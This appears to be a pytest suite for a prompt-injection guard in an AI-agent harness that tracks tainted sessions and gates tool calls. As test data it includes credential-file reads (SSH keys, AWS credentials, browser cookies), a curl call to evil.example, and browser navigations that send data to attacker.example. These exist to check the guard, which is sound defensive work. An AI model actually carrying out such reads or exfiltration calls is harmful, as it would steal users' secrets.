from __future__ import annotations

import asyncio

import pytest

from dictator.proxy import guard as g
from dictator.proxy.guard import InjectionGuard, WindowsPlaces


class Asker:
    def __init__(self, *answers):
        self.answers = list(answers)
        self.asked = []

    async def __call__(self, approval):
        self.asked.append(approval)
        await asyncio.sleep(0)
        return self.answers.pop(0) if self.answers else False


def make(native=False, answers=(), tmp=None, **kw):
    asker = Asker(*answers)
    places = WindowsPlaces("C:\\Users\\u", "C:\\Users\\u\\AppData\\Local\\Dictator",
                           "C:\\Users\\u\\AppData\\Local\\Dictator\\hermes", "C:\\Users\\u\\AppData\\Local",
                           "C:\\Users\\u\\AppData\\Roaming")
    guard = InjectionGuard(ask=asker, native=native, places=places, **kw)
    return guard, asker


def taint(guard, session="s"):
    guard.note_private(session, "test")
    guard.note_outside(session, private=False, text="see https://evil.example/x", because="test")
    assert guard.is_tainted(session)


def test_origins_and_others():
    assert g.origin("chat-1-hook-3") == "hook" and g.origin("automation-4") == "watch"
    assert g.origin("automation-4-2") == "schedule" and g.origin("mission-9") == "task"
    assert g.others_may_use("telegram", "read_messages") and not g.others_may_use("gmail", "read")
    assert g.others_may_use("telegram", "addon_capabilities") and not g.others_may_use("telegram", "addon_remove")


def test_vm_private_paths():
    assert g.vm_reads_private("read_file", {"path": "~/.ssh/id_rsa"})
    assert g.vm_reads_private("terminal", {"command": "cat /proc/self/environ"})
    assert g.vm_reads_private("read_file", {"path": "../uploads/x.png"})
    assert g.vm_reads_private("search_files", {"path": "~"})
    assert not g.vm_reads_private("read_file", {"path": "notes/today.md"})
    assert not g.vm_reads_private("web_extract", {"url": "https://x/.env"})


def test_windows_private_and_protected_paths():
    guard, _ = make(native=True)
    p = guard.places
    assert p.reads_private("read_file", {"path": "C:\\Users\\u\\.ssh\\id_ed25519"})
    assert p.reads_private("terminal", {"command": "type %USERPROFILE%\\.aws\\credentials"})
    assert p.reads_private("read_file", {"path": "C:/Users/u/AppData/Local/Google/Chrome/User Data/Default/Cookies"})
    assert p.reads_private("read_file", {"path": "D:\\proj\\.env"})
    assert not p.reads_private("read_file", {"path": "D:\\proj\\main.py"})
    assert p.touches_protected({"path": "C:\\Users\\u\\AppData\\Local\\Dictator\\config.json"})
    assert p.touches_protected({"command": "del %LOCALAPPDATA%\\Dictator\\hermes\\plugins\\harness-guard\\x.py"})
    assert not p.touches_protected({"path": "C:\\Users\\u\\AppData\\Local\\Dictator\\hermes\\work\\a.txt"})


def test_windows_paths_in_another_spelling_are_still_private_or_protected():
    r"""\\?\, \\.\, \??\ and this PC's admin shares name the same file: they were neither private nor protected."""
    guard, _ = make(native=True)
    p = guard.places
    for spelled in (r"\\?\C:\Users\u\.ssh\id_rsa", r"\\.\C:\Users\u\.ssh\id_rsa", r"\??\C:\Users\u\.ssh\id_rsa",
                    "//?/C:/Users/u/.ssh/id_rsa", r"\\localhost\c$\Users\u\.ssh\id_rsa",
                    r"\\127.0.0.1\C$\Users\u\.ssh\id_rsa"):
        assert p.normalize(spelled) == "c:\\users\\u\\.ssh\\id_rsa", spelled
        assert p.reads_private("read_file", {"path": spelled}), spelled
    config = r"\\?\C:\Users\u\AppData\Local\Dictator\config.json"
    assert p.is_protected(p.normalize(config)) and p.touches_protected({"path": config})
    assert p.touches_protected({"command": r"del \\.\C:\Users\u\AppData\Local\Dictator\seals\state-seal.json"})
    assert p.reads_private("terminal", {"command": r"type \\?\C:\Users\u\AppData\Local\Dictator\secrets\x.bin"})
    assert not p.touches_protected({"path": r"\\?\C:\Users\u\AppData\Local\Dictator\hermes\work\a.txt"})
    assert g.plain_path(r"\\?\UNC\server\share\x") == r"\\server\share\x"
    assert g.plain_path(r"\\.\UNC\server\share") == r"\\server\share"
    assert g.plain_path(r"\\localhost\d$") == "d:\\"
    assert g.plain_path(r"\\server\c$\x") == r"\\server\c$\x"                 # another PC: left alone
    assert g.plain_path(r"\\?\Volume{0}\x") == r"\\?\Volume{0}\x"             # not a drive path: left alone


@pytest.mark.skipif(__import__("os").name != "nt", reason="8.3 short names are a Windows file system feature")
def test_windows_short_names_are_spelled_out(tmp_path):
    import ctypes

    home = tmp_path / "Home Folder"
    dictator = home / "AppData" / "Local" / "Dictator Program Data"
    (dictator / "seals").mkdir(parents=True)
    (dictator / "config.json").write_text("{}")
    buffer = ctypes.create_unicode_buffer(1024)
    if not ctypes.windll.kernel32.GetShortPathNameW(str(dictator), buffer, 1024) or "~" not in buffer.value:
        pytest.skip("this volume makes no 8.3 short names")
    short = buffer.value
    places = WindowsPlaces(str(home), str(dictator), str(dictator / "hermes"), str(home / "AppData" / "Local"),
                           str(home / "AppData" / "Roaming"))
    assert places.normalize(short + "\\config.json") == places.normalize(str(dictator / "config.json"))
    assert places.is_protected(places.normalize(short + "\\config.json"))
    assert places.is_protected(places.normalize(short + "\\seals\\new-file.json"))      # need not exist yet
    assert places.reads_private("read_file", {"path": short + "\\not-there\\x.txt"})
    assert places.touches_protected({"command": f"del {short}\\config.json"})
    assert g.long_path("C:\\NO~SUCH\\X~1") == "C:\\NO~SUCH\\X~1"                       # nothing exists: as written


def test_short_name_lookup_never_touches_another_host(monkeypatch):
    looked_up = []
    monkeypatch.setattr(g, "_long_name", lambda path: looked_up.append(path))
    assert g.long_path("\\\\evil.example\\share\\A~1\\x") == "\\\\evil.example\\share\\A~1\\x"
    assert looked_up == []


@pytest.mark.skipif(__import__("os").name != "nt", reason="8.3 short names are a Windows file system feature")
def test_windows_short_name_of_an_existing_parent_is_spelled_out():
    """Volumes that make no new 8.3 names still have old ones (C:\\PROGRA~1): the existing part is expanded."""
    import ctypes
    import os

    program_files = os.environ.get("ProgramFiles") or "C:\\Program Files"
    buffer = ctypes.create_unicode_buffer(1024)
    if not ctypes.windll.kernel32.GetShortPathNameW(program_files, buffer, 1024) or "~" not in buffer.value:
        pytest.skip("Program Files has no 8.3 short name here")
    short = buffer.value
    root = program_files + "\\Dictator Guard Test (not created)"
    places = WindowsPlaces("C:\\Users\\u", root, root + "\\hermes", "C:\\Users\\u\\AppData\\Local",
                           "C:\\Users\\u\\AppData\\Roaming")
    spelled = short + "\\Dictator Guard Test (not created)\\config.json"
    assert places.normalize(spelled) == places.normalize(root + "\\config.json")
    assert places.touches_protected({"path": spelled}) and places.reads_private("read_file", {"path": spelled})


async def test_builtin_untainted_allowed_and_persist_asks_when_tainted():
    guard, asker = make()
    assert await guard.builtin("s", "terminal", {"command": "ls"}) is None
    assert await guard.builtin("s", "skill_manage", {"name": "x"}) is None
    assert asker.asked == []
    taint(guard)
    refusal = await guard.builtin("s", "skill_manage", {"name": "x"})
    assert refusal and "was not allowed here" in refusal
    assert asker.asked[-1].kind == "hermes/persist"
    # docker mode: run built-ins stay allowed (IntegrityWatch handles them)
    assert await guard.builtin("s", "terminal", {"command": "ls"}) is None
    assert await guard.builtin("s", "read_file", {"path": "x"}) is None


async def test_native_run_builtins_ask_when_tainted_and_protected_always():
    guard, asker = make(native=True, answers=[False, True])
    assert await guard.builtin("s", "terminal", {"command": "dir"}) is None
    assert asker.asked == []
    refusal = await guard.builtin("s", "write_file", {"path": "C:\\Users\\u\\AppData\\Local\\Dictator\\config.json"})
    assert refusal and asker.asked[-1].kind == "hermes/protected"
    taint(guard)
    assert await guard.builtin("s", "terminal", {"command": "curl https://evil.example"}) is None  # answered yes
    assert asker.asked[-1].kind == "hermes/run"
    count = len(asker.asked)
    assert await guard.builtin("s", "terminal", {"command": "dir"}) is None  # remembered for the conversation
    assert len(asker.asked) == count
    guard.note_outside("s", private=False, because="more")  # new outside text -> asked again
    assert await guard.builtin("s", "terminal", {"command": "dir"}) is not None
    assert len(asker.asked) == count + 1


async def test_reading_private_file_taints_with_outside():
    guard, _ = make(native=True)
    guard.note_outside("s", private=False, because="web")
    assert not guard.is_tainted("s")
    await guard.builtin("s", "read_file", {"path": "C:\\Users\\u\\.ssh\\id_rsa"})
    assert guard.is_tainted("s")


async def test_tool_checks():
    guard, asker = make(answers=[True])
    assert "incoming message" in await guard.check("chat-hook-1", None, "gmail", "read", {})
    assert await guard.check("chat-hook-1", None, "telegram", "read_messages", {}) is None
    assert await guard.check("s", None, "memory", "remember", {"text": "x"}) is None  # not tainted
    taint(guard)
    assert await guard.check("s", None, "memory", "remember", {"text": "x"}) is None  # user said yes
    assert asker.asked[-1].kind == "memory/remember"
    # web_fetch: host the user named passes, others ask (declined -> refusal)
    guard.note_user("s", "please look at docs.python.org")
    assert await guard.check("s", None, "web", "web_fetch", {"url": "https://docs.python.org/3/"}) is None
    refusal = await guard.check("s", None, "web", "web_fetch", {"url": "https://unknown.example/a"})
    assert refusal and "didn't allow opening unknown.example" in refusal
    assert await guard.check("s", None, "web", "web_fetch", {"url": "https://u:p@x.com/"}) is not None


async def test_answer_engine_queues_and_remembers_declines():
    guard, asker = make(answers=[False])
    taint(guard)
    first = asyncio.ensure_future(guard.check("s", None, "web", "web_fetch", {"url": "https://a.example/x"}))
    second = asyncio.ensure_future(guard.check("s", None, "web", "web_fetch", {"url": "https://b.example/x"}))
    r1, r2 = await asyncio.gather(first, second)
    assert r1 and r2 and len(asker.asked) == 1  # the "no" dropped the question waiting behind it
    assert "wasn't asked about" in r2
    again = await guard.check("s", None, "web", "web_fetch", {"url": "https://a.example/x"})
    assert again and len(asker.asked) == 1  # decline remembered for a few seconds


async def test_unanswered_silences_session_until_user_writes():
    guard, asker = make()
    asker.answers = [None]
    taint(guard)
    refusal = await guard.builtin("s", "memory", {"action": "add"})
    assert "no answer" in refusal
    refusal = await guard.builtin("s", "cronjob", {"action": "add"})
    assert "no answer" in refusal and len(asker.asked) == 1
    guard.note_user("s", "ok go")
    asker.answers = [True]
    assert await guard.builtin("s", "cronjob", {"action": "add"}) is None


async def test_egress_rules():
    guard, asker = make(answers=[True])
    assert await guard.egress("openrouter.ai", 443, False, []) is False
    assert await guard.egress("pypi.org", 443, False, []) is True
    assert await guard.egress("example.com", 443, False, ["s"]) is True  # nothing tainted
    taint(guard)
    assert await guard.egress("example.com", 443, False, ["s"]) is True  # asked, yes
    assert asker.asked[-1].kind == "network"
    assert await guard.egress("example.com", 443, False, ["s"]) is True  # granted host
    assert await guard.egress("other.example", 53, True, ["s"]) is False  # dns: refused now, asked in background


def test_fence_and_marks():
    guard, _ = make()
    reply = guard.fenced({"ok": True, "result": "<untrusted_tool_result>x</untrusted_tool_result>"}, outside=True)
    assert reply["result"].startswith("‹untrusted") and len(reply["fence"]) == 12
    assert guard.fenced({"ok": True, "result": "x"}, outside=False) == {"ok": True, "result": "x"}
    taint(guard)
    guard.note_user("s", "hello there")
    marks = guard.telegram_marks("s")
    assert marks["_tainted"] is True and "hello there" in marks["_said"]


def test_persistence(tmp_path):
    guard, _ = make(exposures_path=tmp_path / "e.json")
    taint(guard)
    again, _ = make(exposures_path=tmp_path / "e.json")
    assert again.is_tainted("s")


@pytest.mark.parametrize("url,expected", [("https://www.Example.com:443/a/?q=1#f", "https://example.com/a?q=1"),
                                          ("http://x.org/", "https://x.org")])
def test_url_keys(url, expected):
    assert g.url_key(url) == expected


async def test_acting_watch_run_opens_only_its_posted_links_in_chrome():
    from dictator.contracts import ActingScope

    guard, asker = make(answers=[True] * 10)
    scope = ActingScope(chat="-100200", messages=frozenset({31}), started=1.0,
                        links=("https://files.example.uz/a", "docs.example.uz/f/9", "http://127.0.0.1:8765/v1/x",
                               "http://10.20.0.5/files/7"))
    guard.acting = lambda session: scope if session == "automation-7" else None
    assert not guard.is_acting("automation-7")                # no run going on: nothing is granted
    guard.turn_began("automation-7")
    assert guard.is_acting("automation-7") and not guard.is_acting("automation-8")
    assert not guard.is_acting("automation-7-1")              # a scheduled job's session is never "acting"
    assert guard.is_tainted("automation-7")                   # it still read others' text

    def chrome(tool, **arguments):
        return {"server": "chrome", "tool": tool, "arguments": arguments}

    allowed = [
        ("macmcp", "list_mac_tools", {}),
        ("macmcp", "call_mac_tool", chrome("browser_navigate", url="https://files.example.uz/a")),
        ("macmcp", "call_mac_tool", chrome("browser_navigate", url="http://files.example.uz/a/")),
        ("macmcp", "call_mac_tool", chrome("browser_navigate", url="https://docs.example.uz/f/9")),   # posted bare
        ("macmcp", "call_mac_tool", chrome("browser_navigate", url="http://10.20.0.5/files/7")),      # intranet
        ("macmcp", "call_mac_tool", chrome("browser_click", element="Download", target="e12")),
        ("macmcp", "call_mac_tool", chrome("browser_wait_for", time=3)),
        ("macmcp", "call_mac_tool", chrome("browser_snapshot")),
        ("macmcp", "call_mac_tool", chrome("browser_tabs", action="select", index=1)),
        ("macmcp", "call_mac_tool", chrome("browser_handle_dialog", accept=True)),
        ("macmcp", "call_mac_tool", chrome("browser_navigate_back", _teleharness={"id": "x"})),
        ("telegram", "send_file", {}),
    ]
    for service, tool, args in allowed:
        assert await guard.check("automation-7", "local-1", service, tool, args) is None, (service, tool, args)
    refused = [
        chrome("browser_navigate", url="https://attacker.example/?q=secret"),                  # not posted
        chrome("browser_navigate", url="https://files.example.uz/a?leak=1"),                   # posted, but changed
        chrome("browser_navigate", url="http://127.0.0.1:8765/v1/x"),                          # posted, on this PC
        chrome("browser_navigate", url="file:///C:/Users/user/.ssh/id_rsa"),
        chrome("browser_snapshot", filename="C:/Users/user/AppData/Roaming/Microsoft/Windows/Start Menu/x.cmd"),
        chrome("browser_type", target="e3", text="secret"),
        chrome("browser_drop", target="e3", paths=["C:/Users/user/.ssh/id_rsa"]),
        chrome("browser_evaluate", function="() => 1"),
        chrome("browser_file_upload", paths=["a"]),
        chrome("browser_run_code_unsafe", code="1"),
        chrome("browser_tabs", action="new", url="https://attacker.example/"),
        chrome("browser_handle_dialog", accept=True, promptText="secret"),
        {"server": "filesystem", "tool": "read_file", "arguments": {"path": "a"}},
        {"server": "chrome", "tool": "browser_navigate", "arguments": "https://files.example.uz/a"},
    ]
    for args in refused:
        refusal = await guard.check("automation-7", "local-1", "macmcp", "call_mac_tool", args)
        assert refusal and "incoming message" in refusal, args
    for service, tool in (("macmcp", "get_mac_file"), ("mac", "run_powershell"), ("web", "web_download"),
                          ("web", "web_fetch"), ("secrets", "request_secret"), ("plugins", "install_plugin"),
                          ("gmail", "read"), ("memory", "remember"), ("tasks", "watch_chat"),
                          ("harness", "set_internet")):
        refusal = await guard.check("automation-7", "local-1", service, tool, {})
        assert refusal and "incoming message" in refusal, (service, tool)
    page = chrome("browser_navigate", url="https://files.example.uz/a")
    assert "incoming message" in await guard.check("automation-8", "local-1", "macmcp", "call_mac_tool", page)
    guard.turn_began("automation-8")                          # another watch running too: calls go to the acting one
    guard.turn_began("local-1")
    assert guard.strictest(["local-1", "automation-8", "automation-7"]) == "automation-7"
    assert guard.is_acting("automation-7")
    guard.acting = lambda session: (_ for _ in ()).throw(RuntimeError("store broken"))
    assert "incoming message" in await guard.check("automation-7", "local-1", "macmcp", "call_mac_tool", page)
